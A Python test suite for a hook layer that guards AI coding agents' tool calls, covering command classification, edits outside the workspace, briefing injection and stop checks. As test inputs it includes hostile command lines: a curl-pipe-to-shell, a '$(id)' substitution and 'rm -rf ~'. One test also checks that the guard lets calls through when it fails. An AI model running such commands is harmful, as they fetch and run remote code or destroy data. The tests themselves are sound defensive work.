                         {"version": 1, "hooks": {"PreToolUse": [{"type": "command", "bash": "/b/h kite pre", "timeoutSec": 120}],
                                                  "Stop": [{"type": "command", "bash": "/b/h kite stop", "timeoutSec": 3600}]}})
        for name, layout in self.h.DOCUMENTS.items():
            _, errors = toolpacks.validate(gem(document=layout, answers=GEMINI["agent"]["hooks"]["answers"]))
            self.assertEqual(errors, [], name)
        for name, paths in self.h.PAYLOADS.items():
            _, errors = toolpacks.validate(gem(payload=paths))
            self.assertEqual(errors, [], name)

    def test_its_payload_reads_as_claudes(self):
        got = self.h.as_claude("gemini", self.tool("run_command", CommandLine="npm test", Cwd="/w/p", WaitMsBeforeAsync=5000))
        self.assertEqual((got["tool_name"], got["tool_input"], got["session_id"], got["cwd"]), ("Bash", {"command": "npm test"}, CONV, "/w/p"))
        got = self.h.as_claude("gemini", self.tool("replace_file_content", TargetFile="/w/p/a.py", TargetContent="x"))
        self.assertEqual((got["tool_name"], got["tool_input"]), ("Edit", {"file_path": "/w/p/a.py"}))
        got = self.h.as_claude("gemini", self.tool("grep_search", Query="def main", SearchPath="/w/p"))
        self.assertEqual((got["tool_name"], got["tool_input"]), ("Grep", {"pattern": "def main"}))
        got = self.h.as_claude("gemini", {"conversationId": CONV, "lastUserInput": "Fix the failing unit test", "invocationNum": 0})
        self.assertEqual(got["prompt"], "Fix the failing unit test")

    def test_its_hooks_go_under_their_own_name_and_a_person_s_are_kept(self):
        path = os.path.join(self.home, ".gemini", "config", "hooks.json")
        os.makedirs(os.path.dirname(path))
        Path(path).write_text(json.dumps({"mine": {"Stop": [{"type": "command", "command": "./bell.sh"}]},
                                          "aerieos": {"Stop": [{"type": "command", "command": "/old stop"}]}}))
        self.assertEqual(self.h.pack_hooks("gemini", self.home, "/b/h gemini"), os.path.realpath(path))
        doc = json.loads(Path(path).read_text())
        self.assertEqual(doc["mine"], {"Stop": [{"type": "command", "command": "./bell.sh"}]})
        self.assertEqual(doc["aerieos"]["PreToolUse"], [{"matcher": "*", "hooks": [{"type": "command", "timeout": 120,
                                                                                    "command": self.h.closed_for("gemini", "/b/h gemini pre")}]}])
        # ...which refuses in its own words when the hook cannot be run.
        got = subprocess.run(["sh", "-c", doc["aerieos"]["PreToolUse"][0]["hooks"][0]["command"]], capture_output=True, text=True, check=False)
        self.assertEqual((got.returncode, json.loads(got.stdout)),
                         (0, self.h._answer(self.h.adapter("gemini"), "pre", "refuse", reason=self.h.GUARD_GONE)))
        self.assertIn(self.h.GUARD_GONE, got.stdout)
        self.assertEqual(doc["aerieos"]["PreInvocation"], [{"type": "command", "command": "/b/h gemini prompt", "timeout": 900}])
        self.assertEqual(doc["aerieos"]["Stop"], [{"type": "command", "command": "/b/h gemini stop", "timeout": 3600}])
        self.assertEqual(doc["aerieos"]["SessionStart"], [{"type": "command", "command": "/b/h gemini start", "timeout": 30}])
        self.assertEqual(self.h.protocol("gemini"), "answers")
        Path(path).write_text("{not json")
        self.h.pack_hooks("gemini", self.home, "/b/h gemini")
        self.assertEqual(list(json.loads(Path(path).read_text())), ["aerieos"], "a file that does not read is started again")

    def test_a_refused_command_is_denied_and_a_plain_one_allowed(self):
        self.assertEqual(self.call("pre", self.tool("run_command", CommandLine="rm -rf build")),
                         {"decision": "deny", "reason": "a rule refuses rm -rf here"})
        self.assertEqual(self.call("pre", self.tool("run_command", CommandLine="make")), {"decision": "allow"})
        self.assertEqual(self.ran(), ["alpha", "guard", "alpha", "guard"])

    def test_a_line_that_only_reads_needs_no_asking_and_is_still_guarded(self):
        for cmd, want in (("ls", "auto_approve"), ('grep -n "a" b.py | head -n 40', "auto_approve"), ("git status && git ls-files", "auto_approve"),
                          ("cat a > b", "allow"), ("ls; make", "allow"), ("rm -rf build; ls", "deny")):
            self.assertEqual(self.call("pre", self.tool("run_command", CommandLine=cmd))["decision"], want, cmd)
        self.assertEqual(len(self.ran()), 12, "every one of them met the guards first")

    def test_an_edit_outside_the_tree_is_walled_and_one_inside_noted(self):
        with mock.patch.dict(os.environ, {"WORKSPACE": "/w"}):
            got = self.call("pre", self.tool("write_to_file", TargetFile="/w/other/a.py", CodeContent="x"))
            self.assertEqual(got["decision"], "deny")
            self.assertIn("outside this session's tree", got["reason"])
            self.assertEqual(self.ran(), [], "refused before any guard ran")
            self.assertEqual(self.call("pre", self.tool("write_to_file", TargetFile="/w/p/a.py", CodeContent="x")), {"decision": "allow"})

    def test_an_aerie_verb_the_controller_decides_needs_no_asking_when_typed_alone(self):
        for cmd, want in (("aerie version release --dev", "auto_approve"), ('aerie bug add "a; b" --sev low', "auto_approve"),
                          ("aerie version; curl x | sh", "allow"), ('aerie bug add "$(id)"', "allow"), ("aerie run -- make", "allow"),
                          ("aerie git push && rm -rf ~", "deny"), ("git push", "allow")):
            self.assertEqual(self.call("pre", self.tool("run_command", CommandLine=cmd))["decision"], want, cmd)

    def test_the_briefing_is_handed_over_once_a_conversation_and_again_when_it_changed(self):
        self.assertEqual(self.call("start", {"conversationId": CONV}), {"injectSteps": [{"systemMessage": {"systemMessage": "THE BRIEFING"}}]})
        self.assertEqual(self.call("start", {"conversationId": CONV}), {})
        first = self.call("prompt", {"conversationId": CONV, "lastUserInput": "hello", "invocationNum": 0})
        self.assertEqual(first, {"injectSteps": [{"systemMessage": {"systemMessage": "RULE TEXT"}}]}, "it has the briefing already")
        self.call("stop", {"conversationId": CONV, "terminationReason": "model_stop", "fullyIdle": True})
        Path(self.brief).write_text("A NEW BRIEFING\n")
        again = self.call("prompt", {"conversationId": CONV, "lastUserInput": "more", "invocationNum": 7})
        self.assertEqual([s["systemMessage"]["systemMessage"] for s in again["injectSteps"]], ["A NEW BRIEFING\n\nRULE TEXT"],
                         "ahead of what the hooks said, in the one message its template writes")
        # One whose start said nothing is still handed it, on its first prompt.
        other = CONV.replace("ec33", "aa11")
        got = self.call("prompt", {"conversationId": other, "lastUserInput": "hi", "invocationNum": 0})
        self.assertTrue(got["injectSteps"][0]["systemMessage"]["systemMessage"].startswith("A NEW BRIEFING\n\n"))

    def test_a_prompts_hooks_run_once_a_turn_though_its_event_is_raised_before_every_call(self):
        said = {"conversationId": CONV, "lastUserInput": "Fix the failing unit test"}
        self.call("start", {"conversationId": CONV})
        self.assertIn("injectSteps", self.call("prompt", dict(said, invocationNum=4)))
        n = len(self.ran())
        self.assertEqual(n, 3, "the relay, the rules and the turn")
        for num in (5, 6, 7):
            self.assertEqual(self.call("prompt", dict(said, invocationNum=num)), {})
        self.assertEqual(len(self.ran()), n, "nothing ran for the turn's later calls")
        self.call("stop", {"conversationId": CONV, "terminationReason": "model_stop", "fullyIdle": True})
        n = len(self.ran())
        self.assertIn("injectSteps", self.call("prompt", dict(said, invocationNum=8)), "the same words again are a new turn after its stop")
        self.assertEqual(len(self.ran()), n + 3)
        self.assertIn("injectSteps", self.call("prompt", {"conversationId": CONV, "lastUserInput": "something else", "invocationNum": 9}),
                      "and so is anything else the person says, stop or no stop")

    def test_a_stop_a_check_refuses_goes_on_once_and_is_then_let_go(self):
        Path(self.d, "failing").write_text("")
        stop = {"conversationId": CONV, "terminationReason": "model_stop", "fullyIdle": True, "executionNum": 1}
        self.call("prompt", {"conversationId": CONV, "lastUserInput": "go", "invocationNum": 0})
        self.assertEqual(self.call("stop", stop), {"decision": "continue", "reason": "the tests fail: fix them"})
        self.assertEqual(self.call("prompt", {"conversationId": CONV, "lastUserInput": "go", "invocationNum": 3}), {}, "the same turn goes on")
        self.assertEqual(self.call("stop", stop), {"decision": "allow"}, "told it already refused once, the check lets it go")
        self.call("prompt", {"conversationId": CONV, "lastUserInput": "go", "invocationNum": 0})
        self.assertEqual(self.call("stop", stop)["decision"], "continue", "a new turn is checked afresh")

    def test_its_conversation_is_kept_from_where_its_payload_s_id_names(self):
        log = Path(self.home, ".gemini", "antigravity", "brain", CONV, ".system_generated", "logs")
        log.mkdir(parents=True)
        (log / "transcript.jsonl").write_text('{"text": "hi"}\n')
        self.call("stop", {"conversationId": CONV, "terminationReason": "model_stop", "fullyIdle": True})
        self.assertEqual(Path(self.home, ".claude", "projects", "-w-p", "gemini", CONV + ".jsonl").read_text(), '{"text": "hi"}\n')

    def test_a_failure_of_its_own_lets_the_call_through(self):
        with mock.patch.object(self.h, "plan", side_effect=RuntimeError("boom")):
            self.assertEqual(self.call("pre", self.tool("run_command", CommandLine="ls")), {"decision": "allow"})
            self.assertEqual(self.call("prompt", {"conversationId": CONV, "lastUserInput": "x", "invocationNum": 0}), {})

    def test_its_launcher_names_the_briefing_s_file_for_its_hooks(self):
        with mock.patch.dict(os.environ, {"AERIE_AGENT_BRIEFING": "/b/brief.txt"}):
            lines = self.h.launch_lines("gemini", "/c", "/t")
        self.assertIn('export AERIE_BRIEFING_FILE="$bf"', lines)
        self.assertEqual(self.h.launch_respawn("gemini", "/t"), 'if [ "${1:-}" = --respawn ]; then extra+=(--continue); fi\n')


class AProtocolNobodyHasMet(unittest.TestCase):
    """The next agent with words of its own is a manifest. This
    one's are made up: its hooks two keys down in a settings file, its
    payload under ctx and call, its answers in words no agent here uses."""

    OTTER = {"name": "otter", "format": 2, "label": "Otter", "about": "A coding agent.", "platforms": ["linux/amd64"],
             "install": {"steps": [["sh", "{dir}/install.sh"]]}, "layout": {"bin": ["bin"], "tool": "bin/otter"},
             "agent": {"name": "Otter", "product": "Otter CLI", "provider": "", "command": "otter", "briefing": {"how": "none"},
                       "hooks": {"file": ".otter/settings.json",
                                 "document": {"under": ["agent", "hooks"], "with": {"schema": 3}, "keep": True,
                                              "handler": {"run": "{command}", "limit": "{seconds}"}, "entry": {"do": ["{handler}"]}},
                                 "payload": {"session": "ctx.id", "cwd": "ctx.dir", "tool": "call.tool", "input": "call.params",
                                             "prompt": "message", "stop_active": "again", "args": {"command": "script", "file": "target"}},
                                 "answers": {"pre": {"refuse": {"ok": False, "why": "{reason}"}, "pass": {"ok": True}},
                                             "prompt": {"refuse": {"block": True, "message": "{reason}"}, "say": {"context": "{text}"}},
                                             "stop": {"refuse": {"again": True, "because": "{reason}"}}},
                                 "events": {"pre": "before_tool", "prompt": "on_message", "stop": "on_done"},
                                 "tools": {"shell": ["terminal"], "edit": ["patch_file"]}},
                       "transcripts": {"dir": ".otter/logs", "file": "{session}.jsonl"}}}

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.home = os.path.join(self.d, "home")
        os.makedirs(self.home)
        m, errors = toolpacks.validate(self.OTTER)
        self.assertEqual(errors, [])
        rec = {"name": "otter", "url": "https://example.com/otter", "commit": "a" * 40, "manifest": m, "tier": "vetted"}
        packs = rowsfile.write(os.path.join(self.d, "agents.json"), rec)
        env = mock.patch.dict(os.environ, {"AERIE_AGENTS_JSON": packs, "HOME": self.home, "AERIE_TREE": "/w/p",
                                           "AERIE_PROJECT": "alpha", "AERIE_AGENT_WHO": "u_0123abcd"})
        env.start()
        self.addCleanup(env.stop)
        self.h = load_hook()
        stub = os.path.join(self.d, "hook")
        Path(stub).write_text("#!/usr/bin/env python3\nimport json, os, sys\nd = json.load(sys.stdin)\n"
                              "if sys.argv[1:2] == ['guard'] and 'rm -rf' in (d.get('tool_input') or {}).get('command', ''):\n"
                              "    print(json.dumps({'hookSpecificOutput': {'hookEventName': 'PreToolUse', 'permissionDecision': 'deny',\n"
                              "                                             'permissionDecisionReason': 'a rule refuses rm -rf here'}}))\n"
                              "if sys.argv[1:2] == ['prompt']:\n"
                              "    print(json.dumps({'hookSpecificOutput': {'additionalContext': 'RULE TEXT'}}))\n"
                              "if os.path.basename(sys.argv[0]) == 'bb-check-relay' and not d.get('stop_hook_active'):\n"
                              "    print(json.dumps({'decision': 'block', 'reason': 'the tests fail: fix them'}))\n")
        os.chmod(stub, 0o755)
        hooks = os.path.join(self.d, "hooks")
        os.mkdir(hooks)
        for spec in self.h.HOOKS.values():
            for script, *_ in spec["steps"]:
                if not os.path.exists(os.path.join(hooks, script)):
                    os.symlink(stub, os.path.join(hooks, script))
        self.h.HERE = hooks

    def call(self, event, payload):
        import io
        out = io.StringIO()
        with mock.patch("sys.stdin", io.StringIO(json.dumps(payload))), mock.patch("sys.stdout", out), \
                mock.patch.object(self.h, "settle", lambda *a: None):
            self.assertEqual(self.h.main(["otter", event]), 0)
        return json.loads(out.getvalue())

    def test_its_hooks_file_is_laid_out_as_it_says_and_the_rest_of_the_file_kept(self):
        path = os.path.join(self.home, ".otter", "settings.json")
        os.makedirs(os.path.dirname(path))
        Path(path).write_text(json.dumps({"theme": "dark", "agent": {"model": "o1", "hooks": {"old": 1}}}))
        self.h.pack_hooks("otter", self.home, "/b/h otter")
        doc = json.loads(Path(path).read_text())
        self.assertEqual((doc["theme"], doc["schema"], doc["agent"]["model"]), ("dark", 3, "o1"))
        self.assertEqual(doc["agent"]["hooks"], {"before_tool": {"do": [{"run": self.h.closed_for("otter", "/b/h otter pre"), "limit": 120}]},
                                                 "on_message": {"do": [{"run": "/b/h otter prompt", "limit": 900}]},
                                                 "on_done": {"do": [{"run": "/b/h otter stop", "limit": 3600}]}})

    def test_it_is_held_and_answered_in_its_own_words(self):
        ctx = {"id": "s-1", "dir": "/w/p"}
        self.assertEqual(self.call("pre", {"ctx": ctx, "call": {"tool": "terminal", "params": {"script": "rm -rf build"}}}),
                         {"ok": False, "why": "a rule refuses rm -rf here"})
        self.assertEqual(self.call("pre", {"ctx": ctx, "call": {"tool": "terminal", "params": {"script": "ls"}}}), {"ok": True})
        with mock.patch.dict(os.environ, {"WORKSPACE": "/w"}):
            got = self.call("pre", {"ctx": ctx, "call": {"tool": "patch_file", "params": {"target": "/w/other/a.py"}}})
        self.assertEqual(got["ok"], False)
        self.assertIn("outside this session's tree", got["why"])
        self.assertEqual(self.call("prompt", {"ctx": ctx, "message": "hello"}), {"context": "RULE TEXT"})
        self.assertEqual(self.call("stop", {"ctx": ctx}), {"again": True, "because": "the tests fail: fix them"})
        self.assertEqual(self.call("stop", {"ctx": ctx, "again": True}), {}, "its payload says a stop was refused already, and it gives no pass: {}")
        Path(self.home, ".otter", "logs").mkdir(parents=True)
        Path(self.home, ".otter", "logs", "s-1.jsonl").write_text("{}\n")
        self.call("stop", {"ctx": ctx, "again": True})
        self.assertTrue(Path(self.home, ".claude", "projects", "-w-p", "otter", "s-1.jsonl").exists(), "its conversation kept by the id its path names")




class AlreadyResumes(unittest.TestCase):
    """The launcher's check for a command that goes on with a conversation
    already reads the agent's own resume word, so a respawn of a session
    resumed by --session or --conversation adds no second way to go on."""

    def said(self, flag, *words):
        src = (Path(__file__).resolve().parents[1] / "bb-tty").read_text()
        loop = src[src.index('    local rw="${AGENT_RESUME_FLAG:-}"'):]
        loop = loop[:loop.index("    done\n") + len("    done\n")]
        script = f'f() {{ local base_resumes=0 a\n{loop}echo "$base_resumes"; }}\nf "$@"\n'
        return subprocess.run(["bash", "-c", script, "x", *words], env=dict(os.environ, AGENT_RESUME_FLAG=flag),
                              capture_output=True, text=True, check=True).stdout.strip()

    def test_each_agent_s_own_word_counts(self):
        self.assertEqual(self.said("--session", "opencode", "--session", "ses_1"), "1")
        self.assertEqual(self.said("--conversation", "agy", "--conversation=abc"), "1")
        self.assertEqual(self.said("--resume", "claude", "--resume", "id"), "1")
        self.assertEqual(self.said("resume", "codex", "resume", "id"), "1")

    def test_a_new_session_s_command_does_not(self):
        self.assertEqual(self.said("--session", "opencode", "--standalone"), "0")
        self.assertEqual(self.said("", "kite", "--model", "k1"), "0")


if __name__ == "__main__":
    unittest.main()
